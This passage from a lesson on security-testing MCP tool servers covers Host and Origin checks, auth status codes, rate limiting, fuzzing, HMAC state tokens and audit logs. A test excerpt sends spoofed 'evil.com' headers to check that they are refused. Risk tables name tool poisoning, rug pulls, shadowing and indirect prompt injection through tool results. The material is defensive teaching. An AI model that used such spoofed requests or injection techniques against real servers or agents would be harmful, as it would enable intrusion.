- **Why `validate_token_resource` is `False`.** The status the SDK gives when `validate_token_resource=True` refuses a mismatched `AccessToken.resource` is not stated on the pages, so the exact status is not known and this test sets it to `False`. Also, no page confirms that `AccessToken.resource` must equal `resource_server_url` character for character (a URL type may add a trailing slash), so `True` could fail for a reason unrelated to what the test checks. ([sdk-auth](https://py.sdk.modelcontextprotocol.io/run/authorization/))
- **Why "wrong audience" is a rejected token here.** The guide says returning `None` from `verify_token` produces a `401` challenge. A real verifier returns `None` when `jwt.decode(..., audience=...)` fails. So the stub returns `None` for `wrong-audience`. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
- **Why `transport_security=SETTINGS`.** Same settings as 7a, so the `Host` check accepts `localhost` and the request reaches the auth layer. Run this file in its own process, not together with 7a (entering `session_manager.run()` twice in one process can fail).
- **Assert `insufficient_scope`, not `scope=`.** The Python tab says "The SDK doesn't put `scope` in its challenges."
- **Could not be confirmed from the pages.** Which `AccessToken` fields are required (the page names `token`, `client_id`, `scopes`, `resource`, `subject`, `expires_at`, `claims`; the sample passes only five: `token`, `client_id`, `scopes`, `resource` and `expires_at`, and whether `expires_at` accepts an integer is also unconfirmed). The `/mcp` path and the `tools/list` method body are assumptions. The SDK authorization page does not mention `403` or `insufficient_scope`; that statement is only on the guide page. If a line fails, read the traceback before changing the test.

**7c. Reference excerpt: the SDK's own test (do not copy; it cannot run as written).**

```python
# test_http_security.py  (imports and the helpers _initialize_body, _base_headers,
# SERVER_NAME, BASE_URL are defined elsewhere in the SDK test file and not shown here)
@asynccontextmanager
async def streamable_http_security_client(security_settings=None):
    session_manager = StreamableHTTPSessionManager(
        app=Server(SERVER_NAME), security_settings=security_settings)
    app = Starlette(routes=[Mount("/", app=session_manager.handle_request)])
    async with session_manager.run():
        async with httpx2.AsyncClient(
            transport=StreamingASGITransport(app), base_url=BASE_URL) as client:
            yield client

@pytest.mark.anyio
async def test_invalid_origin_header():
    settings = TransportSecuritySettings(
        enable_dns_rebinding_protection=True, allowed_hosts=["127.0.0.1:*"])
    async with streamable_http_security_client(settings) as client:
        response = await client.post("/", json=_initialize_body(),
            headers=_base_headers() | {"Origin": "http://evil.com"})
        assert response.status_code == 403
        assert response.text == "Invalid Origin header"

@pytest.mark.anyio
async def test_invalid_host_header():
    settings = TransportSecuritySettings(enable_dns_rebinding_protection=True)
    async with streamable_http_security_client(settings) as client:
        response = await client.post("/", json=_initialize_body(),
            headers=_base_headers() | {"Host": "evil.com"})
        assert response.status_code == 421
        assert response.text == "Invalid Host header"
```

Not run by the content team — you will run and verify it in the lab.

This is the SDK's reference test, reformatted, kept as an excerpt only. The file was fetched through a processing tool, not byte-checked. ([sdk-test](https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/tests/server/test_streamable_http_security.py))

- **What it asserts.** A bad `Origin` (`http://evil.com`) gives `403` with body "Invalid Origin header". A bad `Host` (`evil.com`) gives `421` with body "Invalid Host header". Exact statuses make the test fail on a regression.
- **The app.** `mcp.streamable_http_app()` "returns a **Starlette application**", so an ASGI test client can drive it. A mounted sub-app's lifespan never runs, so the host must enter `mcp.session_manager.run()`, or the first request fails with `RuntimeError: Task group is not initialized. Make sure to use run().` ([asgi](https://py.sdk.modelcontextprotocol.io/run/asgi/)) The SDK test enters `session_manager.run()` for this reason.
- **Default protection.** With no `transport_security=`, `streamable_http_app()` accepts only localhost `Host` values. Behind a real hostname every request gets `421 Misdirected Request`. The server logs "WARNING mcp.server.transport_security: Invalid Host header: mcp.example.com". The client sees `MCPError: Server returned an error response` because the 421 body is not JSON. The fix is `TransportSecuritySettings(allowed_hosts=["mcp.example.com", "mcp.example.com:*"], allowed_origins=["https://app.example.com"])`. Entries are exact strings, so list both the bare host and the `:*` form. ([troubleshooting](https://py.sdk.modelcontextprotocol.io/troubleshooting/index.md), [asgi](https://py.sdk.modelcontextprotocol.io/run/asgi/))
- **Auth statuses to assert in the same style.** No token gives `401` with `WWW-Authenticate`. A valid token lacking a scope gives `403` with `error="insufficient_scope"`. A wrong audience gives `401`. An unreachable JWKS or introspection endpoint gives `5xx`. In Python, `verify_token` returning `None` gives a `401` challenge and a token missing one of `required_scopes` gives a `403` challenge. The SDK does not put `scope` in its challenges. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization)) No official example of an in-process 401/403 test was found, so test 7b above is the content team's own. The SDK test covers only 403 (Origin) and 421 (Host).
- **Observed, and not confirmed.** `StreamingASGITransport` is imported from `tests.interaction.transports` inside the SDK repository. The checker did not find it anywhere in the installed `mcp` 2.3.0 package (code-check.md, block 03). The 7a test, with stock `httpx2.ASGITransport` and `transport_security=`, passed on mcp 2.3.0 and httpx2 2.16.2 (block 41). Docs pages do not state either result. Whether a stock `httpx2` ASGI transport buffers streamed responses in general was not confirmed. If 7a fails on your versions, use the real server on a local port plus `curl`, as in section 6.
- **Known issue.** python-sdk issue 3494 (open when read): a streamable-HTTP ASGI response can end before the last body chunk ("ASGI callable returned without completing response."). Seen mainly with real uvicorn servers restarted inside one process; reported with mcp 2.2.0 and 1.30.0. Parts were fixed upstream in `sse-starlette` 3.5.0 and 3.7.1. If a test hangs or truncates, start a fresh process instead of restarting a server in-process. (The advice is content team's.) ([issue-3494](https://github.com/modelcontextprotocol/python-sdk/issues/3494))

### Part 8 — a rate limiter tested with a fake clock (learning prototype)

```python
# ratelimit.py
class TokenBucket:
    def __init__(self, capacity: int, per_second: float, clock):
        self.capacity, self.rate, self.clock = capacity, per_second, clock
        self.state: dict[str, tuple[float, float]] = {}

    def allow(self, key: str) -> bool:
        now = self.clock()
        tokens, last = self.state.get(key, (float(self.capacity), now))
        tokens = min(self.capacity, tokens + (now - last) * self.rate)
        allowed = tokens >= 1
        self.state[key] = (tokens - 1 if allowed else tokens, now)
        return allowed


# test_ratelimit.py
from ratelimit import TokenBucket

class FakeClock:
    now = 0.0
    def __call__(self): return self.now

def test_limit_is_per_caller_and_refills():
    clock = FakeClock()
    bucket = TokenBucket(capacity=2, per_second=1, clock=clock)
    assert bucket.allow("alice") and bucket.allow("alice")
    assert not bucket.allow("alice")        # third call at once is refused
    assert bucket.allow("bob")              # another caller is not affected
    clock.now += 1.0                        # one second passes, no sleep
    assert bucket.allow("alice")
```

Not run by the content team — you will run and verify it in the lab.

Wire it into the tool, with the verified caller as the key (the `get_access_token` import is from section 3.15; over `stdio` or the in-memory client it is `None`, so the key is "anonymous"):

```python
token = get_access_token()
if not bucket.allow(token.subject if token else "anonymous"):
    raise ToolError("Rate limit reached. Wait a few seconds and try again.")
```

Not run by the content team — you will run and verify it in the lab.

- The token bucket and the fake-clock test are the content team's design. The spec gives no algorithm. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools)) No official doc was found on testing rate limits or timeouts.
- A fake clock keeps the test instant and exact. A test that uses `sleep` is slow and flaky. (Team advice.)
- `raise ToolError` is the "tool error" choice from section 3.11: the model can wait. The other choice is HTTP `429` with `Retry-After`. Document which you chose.
- An in-process dict limits only one worker. A multi-process deployment needs a shared store such as Redis. (Team advice, not from a source.)
- `AccessToken.subject` comes from the `sub` claim in the docs' example. If your verifier does not fill it, key on `client_id`. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

### Part 9 — property-based and fuzz tests (learning prototype)

**Property-based testing** means you state a rule that must hold for all inputs and a library generates many inputs to try to break it. Hypothesis: `pip install hypothesis`; `@given` is "the standard entrypoint". The docs' example `@given(st.integers(0, 200))` on `def test_integers(n): assert n < 50` reports `Failing test case: test_integers(n=50,)`. The quickstart page does not explain shrinking, so this lesson does not teach it. ([hypothesis](https://hypothesis.readthedocs.io/en/latest/quickstart.html))

The SDK validates arguments against the input schema before your function runs, and invalid input returns a tool error. So a fuzz test has two targets. ([errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md))

```python
# test_fuzz.py
import pytest
from hypothesis import given, strategies as st
from server import fetch_ticket

@given(st.text())
def test_function_body_never_crashes_oddly(ticket_id):
    try:
        assert fetch_ticket(ticket_id) == "Printer on floor 2 is offline"
    except LookupError:
        pass                      # the only allowed failure

@pytest.mark.anyio
@pytest.mark.parametrize("bad", [123, None, ["T-1001"], {"id": 1}])
async def test_schema_layer_refuses_wrong_types(client, bad):
    result = await client.call_tool("get_ticket", {"ticket_id": bad})
    assert result.is_error
```

Not run by the content team — you will run and verify it in the lab.

- Target 1 is a plain function with generated valid values (here any text). Target 2 is `client.call_tool` with wrong types, which exercises the schema layer. In the folder's code check, a wrong-type call was refused before the function ran with a pydantic validation text. (Observation from `code-check.md`.)
- The Hypothesis test is deliberately a plain (non-async) function: no source shows how to combine Hypothesis with async tests. Keep Hypothesis on plain functions. The async test uses plain `parametrize`, not Hypothesis.
- Not found in any official page: guidance on fuzzing URI templates, or a Hypothesis recipe for MCP. This is a gap, not a claim.

### Part 10 — `requestState` integrity, test first (learning prototype)

```python
# state.py
import base64, hashlib, hmac, json, time

SECRET = b"test-only-secret"

def _b64(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).decode()

def _digest(params: dict) -> str:
    return hashlib.sha256(json.dumps(params, sort_keys=True).encode()).hexdigest()

def make_state(principal, method, params, ttl=300, now=None) -> str:
    now = time.time() if now is None else now
    body = json.dumps({"p": principal, "m": method, "d": _digest(params),
                       "exp": now + ttl}, sort_keys=True).encode()
    return _b64(body) + "." + _b64(hmac.new(SECRET, body, hashlib.sha256).digest())

def check_state(state, principal, method, params, now=None) -> bool:
    now = time.time() if now is None else now
    try:
        body_b64, sig_b64 = state.split(".")
        body = base64.urlsafe_b64decode(body_b64)
        good = hmac.new(SECRET, body, hashlib.sha256).digest()
        if not hmac.compare_digest(good, base64.urlsafe_b64decode(sig_b64)):
            return False
        data = json.loads(body)
    except Exception:
        return False
    return (data["p"], data["m"], data["d"]) == (principal, method, _digest(params)) \
        and now < data["exp"]
```

```python
# test_state.py
from state import make_state, check_state

P = {"city": "Oslo"}

def test_valid_state_passes():
    assert check_state(make_state("alice", "tools/call", P, now=0), "alice", "tools/call", P, now=1)

def test_flipped_byte_rejected():
    s = make_state("alice", "tools/call", P, now=0)
    assert not check_state(s[:5] + ("A" if s[5] != "A" else "B") + s[6:], "alice", "tools/call", P, now=1)

def test_other_principal_other_method_other_params_expired_rejected():
    s = make_state("alice", "tools/call", P, now=0)
    assert not check_state(s, "mallory", "tools/call", P, now=1)
    assert not check_state(s, "alice", "resources/read", P, now=1)
    assert not check_state(s, "alice", "tools/call", {"city": "Rome"}, now=1)
    assert not check_state(s, "alice", "tools/call", P, now=301)
```

Not run by the content team — you will run and verify it in the lab.

- The three fields (principal, method plus parameter digest, expiry) are the ones the MRTR page says the server SHOULD bind. The code is the content team's. HMAC is named by the page as an example. ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))
- `hmac.compare_digest` compares without leaking timing. (Team advice.)
- **What this does not do.** The same valid state can be sent twice within five minutes. The page says these fields "do not by themselves guarantee single-use". For a one-time action, record redeemed states on the server and refuse the second. Write that test too: send the same valid state twice and expect the second to fail. ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))
- In production keep `SECRET` out of code (topic 1.6). The test secret here is fake.

### Part 11 — audit log test and a mocked downstream API (learning prototype)

```python
# audit.py
import logging
log = logging.getLogger("tickets.audit")
SENSITIVE = {"api_key", "token", "password"}

def audit(tool: str, subject: str, args: dict, outcome: str) -> None:
    safe = {k: "[redacted]" if k in SENSITIVE else v for k, v in args.items()}
    log.info("tool=%s subject=%s args=%s outcome=%s", tool, subject, safe, outcome)


# test_audit.py
import logging
from audit import audit

def test_one_record_with_identity_and_no_secret(caplog):
    caplog.set_level(logging.INFO, logger="tickets.audit")
    audit("get_ticket", "alice", {"ticket_id": "T-1", "api_key": "sk-fake"}, "ok")
    assert len(caplog.records) == 1
    line = caplog.records[0].getMessage()
    assert "alice" in line and "get_ticket" in line and "T-1" in line
    assert "sk-fake" not in line
```

Not run by the content team — you will run and verify it in the lab.

- Redaction follows the two sources that pull in different directions: OWASP wants full parameters, the auth guide wants no secrets. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization)) `caplog` is a pytest feature, used here as team advice. A key-name list is a weak filter: it misses a secret placed in a free-text field.
- **Mocking the downstream API.** RESPX (`pip install respx`) patches HTTPX. The docs' example: `@respx.mock`, `my_route = respx.get("https://foo.bar/").mock(return_value=Response(204))`, then `assert my_route.called`. ([respx](https://lundberg.github.io/respx/)) RESPX targets `httpx`. The SDK's auth guide uses `httpx2`. Whether RESPX works with `httpx2` was not checked. If it does not, replace the downstream function with a plain stub, as `fetch_ticket` does in part 1.

---

## 6. Real-world use

### A risk table for a real server

In production, the risk list is a written document that is reviewed. Here is a starting table. The last column is the content team's judgement.

| Risk | Mitigation | Source | Can an in-memory test prove the fix? |
|---|---|---|---|
| Unvalidated tool input | Validate all tool inputs. The SDK already rejects arguments that break the input schema. | [spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools), [errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md) | Yes |
| Error text or logs that leak internals or secrets | Generic errors to clients, details in your own logs, no credentials in logs. | [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization) | Yes |
| No access control on a tool | Implement proper access controls. | [spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools) | No, needs a token over HTTP |
| Token passthrough | Accept only tokens issued for this server. Check the audience. | [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices) | No |
| Broad scopes | Minimal scope first, raise with targeted challenges, check scopes on the server. | [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices) | No |
| State handle hijacking | Random handles, bound to the user from the verified token, with expiry. | [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices) | No, needs two users |
| No rate limit | Rate limit tool invocations. Per-caller token bucket (section 5, part 8). | [spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools) | Yes, with a fake clock (updated 2026-11, deepening) |
| Local server reachable by DNS rebinding | Prefer `stdio`. On HTTP, require a token and check `Host` and `Origin`. | [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices), [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization) | No |
| Tool description changed after approval (rug pull) | Pin reviewed definitions with a hash and require review on change. | [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [invariant](https://invariantlabs.ai/blog/mcp-security-notification) | Yes, as a contract test on your own `tools/list` (section 5, part 5; updated 2026-11, deepening) |
| Confused deputy (proxy servers only) | Per-client consent registry, exact `redirect_uri` matching, `state` validation. | [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices) | No |
| Mix-up (clients, added 2026-11) | Record the issuer, compare `iss` as a plain string. | [auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization) | Yes, as a plain function (section 5, part 4) |
| SSRF (clients and URL-fetching tools, added 2026-11) | HTTPS only, block private ranges with a vetted library, validate every redirect, pin DNS resolution. | [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices) | Partly. Needs a mocked resolver |

Content team's advice: for a mock internal API wrapper, the two best first fixes are the top two rows. Both can be tested without an authorization server. List every risk, and test the risk you fix first. (Updated 2026-11, deepening: rate limiting now has a worked test in section 5, part 8.)

**More rows (added 2026-11, deepening).**

| Risk | Mitigation | Source | In-memory test? |
|---|---|---|---|
| Poisoned text in a description or schema | Treat the entire schema as an injection surface. Lint plus contract hash. | [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html) | Yes (part 5) |
| Tool shadowing across servers | Prefix names in an aggregator; isolate servers with a proxy or gateway. | [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools) | Partly: test name collisions in your aggregator |
| Untrusted text in tool results (trifecta) | Treat results as untrusted data; remove one leg; human approval for sends and writes. | [willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/), [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html) | Partly: assert untrusted text is labelled and never picks write-tool arguments (team advice) |
| Path traversal, command injection | Resolve then `is_relative_to`; list argv, no `shell=True`. | [pathlib](https://docs.python.org/3/library/pathlib.html), [subprocess](https://docs.python.org/3/library/subprocess.html) | Yes (part 6) |
| Tampered or replayed `requestState` | HMAC or AEAD with principal, request id and expiry; server-side single use. | [mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr) | Yes (part 10) |
| Missing or leaky audit trail | One redacted record per call with caller identity. | [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html) | Yes (part 11); identity needs HTTP |
| Malicious or look-alike package | Pin versions and hashes; verify names; review before install. | [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [registry](https://modelcontextprotocol.io/registry/about) | No: a lockfile and CI scan (see limits) |
| Local server with full privileges | Sandbox with minimal privileges; no network unless needed. | [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices), [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html) | No: a container check (team advice) |

### Attack-to-test map (added 2026-11, deepening)

Content team's advice, not from a source. One test idea per new attack or risk.

| Attack or risk | Test that would catch it | Layer |
|---|---|---|
| Poisoning | Description lint plus contract hash | 2 |
| Rug pull | Pinned hash fails CI on any description change | 2 |
| Shadowing | Aggregator prefixes names; collision test | 2 |
| Trifecta | Inventory the three legs per deployment | review |
| Rate limit | Fake-clock bucket test | 1 |
| HTTP layer | 401, 403, 421 and Origin 403 | 3 (ASGI) |
| Fuzz | Hypothesis on the tool function | 1 |
| Supply chain | Pinned lockfile; a dependency scan such as `pip-audit` (not opened, not verified) | CI |
| Sandbox | Run the server in a container with no network; check it cannot reach `169.254.169.254` | CI |
| Traversal and injection | Part 6 tests | 1 |
| Audit | `caplog` test | 1 |
| `requestState` | HMAC tests | 1 |

Keep the in-memory `Client` for MCP contract tests. Drive auth, `Host` and `Origin` only through the ASGI layer, because `get_access_token()` is `None` in memory.

### A first-look hardening checklist for the ticket server (added 2026-11, deepening)

Content team's advice. Answer each with a test or a written decision.

1. Does any error text contain a secret? (part 1 to 3)
2. Is every tool argument validated, and what happens with a wrong type? (part 9)
3. Does a path or command ever reach the disk or a shell? (part 6)
4. Who is the caller, and is it in the log? (part 11)
5. What stops one caller from flooding the tool? (part 8)
6. Which of the three trifecta legs does this server supply? (section 3.10)
7. Would a change to a description be noticed in review? (part 5)
8. How is the server started, and with what privileges? (section 3.13)

### Attack-to-fix map (added 2026-11)

Content team's advice, not from the docs.

| Attack | Fix | Who mostly faces it |
|---|---|---|
| Confused deputy | Per-client consent registry plus exact `redirect_uri` match | OAuth proxies |
| Token passthrough | `audience` check plus a separate downstream token | Any server that accepts tokens |
| SSRF | Block private IPs through a vetted library, validate redirects | Clients, and tools that fetch URLs |
| Mix-up | Record issuer, compare `iss` | Clients |
| Local compromise | `stdio` or token or unix socket, plus host allow-list | Local servers |

A simple tool server mostly faces token passthrough, local compromise and handle hijacking. The first reference for all of these is the [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices) page. Content team's advice: test at layer 3 that a wrong audience gets `401`. Keep all tests offline and mock the downstream API.

### What the client side is expected to do

The server is not the only guard. The spec says clients SHOULD confirm sensitive operations, show tool inputs to the user before the call, validate tool results before passing them to the LLM, implement timeouts, and log tool usage for audit. It also says there SHOULD always be a human in the loop with the ability to deny tool invocations. Clients MUST treat tool annotations as untrusted unless they come from trusted servers. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

Do not rely on this when you write a server. You do not control which client connects.

### Layer 3: checking authentication over HTTP

Start your 5.6 server over HTTP. The docs give two smoke tests with curl. A **smoke test** is a quick check that the basic thing works at all. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

```bash
# learning prototype: two smoke tests copied from the docs
curl -i -X POST http://localhost:3000/mcp
curl http://localhost:3000/.well-known/oauth-protected-resource/mcp
```

Not run by the content team — you will run and verify it in the lab.

- The first should print a `401` with a `WWW-Authenticate` header.
- The second should print the protected resource metadata.
- A valid token that lacks a required scope gets `403` with `error="insufficient_scope"`.
- The docs use port `3000` (`mcp.run(transport="streamable-http", port=3000)`). ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization)) The README never calls any port a default. Use the port your server prints when it starts. ([README](https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/README.md))

### Layer 3 and manual checks: the MCP Inspector

The MCP Inspector is the official tool for looking at a server by hand. One package holds three clients. ([inspector](https://modelcontextprotocol.io/docs/tools/inspector))

| Client | How to start it | Use |
|---|---|---|
| Web | `npx @modelcontextprotocol/inspector` | Click through tools by hand. |
| CLI | add `--cli` | "A scriptable, machine-readable client for CI". |
| TUI | add `--tui` | A text interface in the terminal. |

Examples from the docs:

```bash
# learning prototype: commands copied from the docs
npx @modelcontextprotocol/inspector --cli node path/to/server/index.js --method tools/list
npx @modelcontextprotocol/inspector --server-url https://api.example.com/mcp --transport http
```

Not run by the content team — you will run and verify it in the lab.

- The first lists the tools of a server started with `node`. The docs example is a Node.js server. resources.md does not show the same command for a Python server.
- The second points the Inspector at a remote server.
- The Inspector needs Node.js 22.23.4+, 24.22.1+ or 26.12.1+. It runs with `npx`, so there is nothing to install.
- For a Python server, the README opens it in the Inspector with `uv run mcp dev server.py`. The `cli` extra adds `mcp dev`, `mcp run` and `mcp install`. ([README](https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/README.md))
- A warning from the Inspector itself: it stores OAuth tokens and `env:` values in the OS keychain, or unencrypted in `~/.mcp-inspector/secrets.json` when no keychain exists. Do not give it production secrets on a shared machine.

Source for this block: [inspector](https://modelcontextprotocol.io/docs/tools/inspector).

### What a production token check looks like

In 5.6 you may have used a fixed list of tokens. A production server checks a signed token instead. This is the docs' verifier, shortened.

```python
# production-ready pattern, shortened excerpt from the docs. Not runnable on its own:
# imports, constants and the end of verify_token are omitted.
class JWTTokenVerifier(TokenVerifier):
    def __init__(self) -> None:
        metadata = httpx2.get(METADATA_URL).raise_for_status().json()
        if metadata["issuer"] != ISSUER:
            raise RuntimeError(f"Unexpected issuer: {metadata['issuer']}")
        self.jwks_client = jwt.PyJWKClient(metadata["jwks_uri"], timeout=5)

    async def verify_token(self, token: str) -> AccessToken | None:
        try:
            signing_key = await asyncio.to_thread(
                self.jwks_client.get_signing_key_from_jwt, token
            )
            claims = jwt.decode(
                token,
                signing_key,
                algorithms=["RS256"],
                issuer=ISSUER,
                audience=MCP_SERVER_URL,
                leeway=30,
                options={"require": ["exp"]},
            )
        except jwt.PyJWKClientConnectionError:
            raise
        except jwt.PyJWTError:
            return None
        ...
```

Not run by the content team — you will run and verify it in the lab.

Source: [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization). The full file is on that page. Its install line is `pip install "mcp>=2.2" "httpx2>=2.5" "pyjwt[crypto]>=2.14"`.

**What each important part does**

- Terms in this code. A **JWT** (JSON Web Token) is an access token that carries signed claims, so the server can check it without calling anyone. **JWKS** is the web address where the authorization server publishes the keys used to check token signatures. An **introspection endpoint** is a web address where the server can ask the authorization server "is this token valid?" instead. An **ID token** is a token that proves who signed in, meant for the client and not for your server.
- A `TokenVerifier` subclass implements `async verify_token(self, token) -> AccessToken | None`. Returning `None` produces a `401` challenge. A token that lacks one of the `required_scopes` gets a `403` challenge. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
- `issuer=ISSUER` accepts tokens from one issuer only. The guide says: accept only one issuer.
- `audience=MCP_SERVER_URL` is the audience check. It is the mitigation for token passthrough: a token issued for some other service is rejected. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- `except jwt.PyJWTError: return None` turns any bad token into a `401`.
- `except jwt.PyJWKClientConnectionError: raise` is different on purpose. If the key server cannot be reached, the token is not known to be bad. The guide says to return a `5xx`, not a `401`, when the JWKS or introspection endpoint is unreachable.
- The guide also says to accept only access tokens, never ID tokens.

Source for the bullets: [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization).

One more server-side setting for HTTP. The auth guide says its examples listen only on localhost and reject requests with any other `Host` header. If you change `host` and leave out `transport_security`, the Python SDK checks neither the `Host` nor the `Origin` header. To keep the checks, pass `host` and a `TransportSecuritySettings` object (from `mcp.server.transport_security`, with fields `allowed_hosts` and `allowed_origins`) as `transport_security` to `mcp.run`. A refused `Host` returns `421` in the Python SDK. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization)) A host must match the `Host` header exactly, including the port if it has one, and an origin must include its scheme. End an entry with `:*` to accept any port. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization)) The authorization page shows `mcp.run`. The 5.6 lesson shows `mcp.streamable_http_app(transport_security=...)`. The two name different entry points. Check which one your installed version accepts, and test it in the lab.

### Where the tests run

Content team's advice: keep layer 1 and layer 2 tests offline, with the internal API mocked, so they need no key, no model and no cost. Then they can run on every change. Topic 13.2 puts them in a pipeline.

---

## 7. Limits, alternatives and trade-offs

**Limits of in-memory tests**

- **No transport.** The in-memory connection has no subprocess and nothing on a wire. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/)) So it cannot show an HTTP status code, a header check or a real token. Those need layer 3.
- **No model.** These tests prove what the server does with a given call. They do not prove that a model will choose the right tool or read your error message well. That is evaluation, in module 9.
- **A passing test proves one case.** The leak test proves that one fake key does not appear in one error path. It does not prove the server has no leaks.
- **Names move.** The practice is Emerging. Older SDK versions used different helpers. Check names against your installed `mcp` version.

**Limits of the security guidance**

- **Rate limiting and timeouts (updated 2026-11, deepening).** The spec requires rate limiting but gives no algorithm, header or error code. No official doc was found on testing rate limits or timeouts. Part 8 is the content team's design, not a documented recipe. Timeouts are not tested in this lesson.
- **Tool poisoning defences (updated 2026-11, deepening).** They are Emerging. They come from Invariant Labs and OWASP, not from the MCP spec. The spec has no rule that a client must re-approve a changed tool definition after `list_changed` (not found). Hash pinning protects only a client or a CI that checks the hash. A lint test is a heuristic and will not stop a determined author.
- **No technical cure for indirect injection.** Willison: "we still don't know how to 100% reliably prevent this". Labels and filters lower risk. Removing a trifecta leg is the reliable step. ([willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/))
- **Registry limits.** The Registry verifies who owns a namespace, not whether the code is safe, and it is in preview. Signed MCP artifacts, publisher verification beyond namespace auth and dependency scanning for MCP servers: no source opened. ([registry](https://modelcontextprotocol.io/registry/about))
- **Sandbox limits.** A bare chroot is not a process sandbox. Claude Code does not sandbox its MCP servers. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [cc-sandbox](https://code.claude.com/docs/en/sandboxing))
- **HTTP-layer test limits.** The test helper used by the SDK lives in the SDK's own test folder. A streaming-response issue (3494) is open. No official in-process 401/403 test was found. ([sdk-test](https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/tests/server/test_streamable_http_security.py), [issue-3494](https://github.com/modelcontextprotocol/python-sdk/issues/3494))
- **`requestState` limits.** HMAC stops tampering and cross-user reuse, not replay inside the time window. Single use needs server-side bookkeeping. ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))
- **Fuzz limits.** No official guidance on fuzzing MCP tools or URI templates was found. Hypothesis here covers plain functions only.
- **Attack mitigations are Emerging (added 2026-11).** They rest on OAuth 2.1 drafts. The Authorization Response Validation rule depends on honest servers sending `iss`. A future revision is expected to upgrade `iss` from SHOULD to MUST. ([auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization))
- **Mix-up limits (added 2026-11).** PKCE alone does not stop it, and resource indicators do not help. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- **SSRF limits (added 2026-11).** A DNS name can resolve to a safe address at check time and a private one at fetch time. Pin the resolution. Hand-written IP validation is easy to bypass. An egress proxy is an option, at the cost of running one. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- **Not every server faces every attack (added 2026-11).** Confused deputy needs a proxy that uses a static client ID. Do not build a consent registry for a server that is not a proxy.
- **Not tested here.** Confused deputy, SSRF at the network level and local compromise need a real transport or a real authorization server. The authorization page names Keycloak (started with `--features=cimd,resource-indicators`, experimental support) for experiments. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
- **Annotations are not a guard.** Clients MUST treat tool annotations as untrusted unless they come from trusted servers. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

**Alternatives**

| Alternative | What it gives you | Trade-off | Maturity |
|---|---|---|---|
| Plain function tests only | Fast, simple, no SDK involved. | Misses the contract: `is_error`, schema checks, error masking. | Established |
| In-memory `Client(mcp)` tests | The real client and server code, no network. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/)) | No HTTP, so no auth checks. | Emerging |
| `inline-snapshot` comparison of the whole result | One assertion covers every field. Install with `uv add --dev pytest inline-snapshot`. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/)) | You must clear `result.meta` first. Whole-result checks break when any field changes. | Emerging |
| Inspector `--cli` | A scriptable client for CI that works against a running server. ([inspector](https://modelcontextprotocol.io/docs/tools/inspector)) | Needs Node.js. resources.md does not cover its exit codes or CI recipes. | Emerging |
| curl smoke tests | Shows the real `401` and headers. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization)) | Checks status only, not tool behaviour. | Established |

**When not to use each**

